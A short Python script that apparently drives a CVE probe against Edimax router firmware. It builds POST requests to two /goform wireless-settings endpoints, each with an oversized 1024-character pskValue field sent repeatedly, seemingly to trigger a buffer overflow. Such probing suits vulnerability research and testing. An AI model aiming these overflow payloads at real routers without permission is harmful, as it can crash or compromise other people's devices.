import sys
sys.path.insert(0, '/tmp')
import edimax_known_cve_probe2 as p
p.OUT = '/tmp/edimax-pskvalue-repeats.json'
cases = []
base_body = 'method=2&ssid=testssid&wpaCipher=2&pskFormat=0&band=4&isApply='
for fn in ('formWlbasic','formiNICbasic'):
    for rep in (1,2,3):
        cases.append({'name':f'{fn}_method2_pskValue_1024_repeat{rep}','path':f'/goform/{fn}','body':base_body+f'&pskValue={"A"*1024}','markers':[]})
p.CASES = cases
p.main()
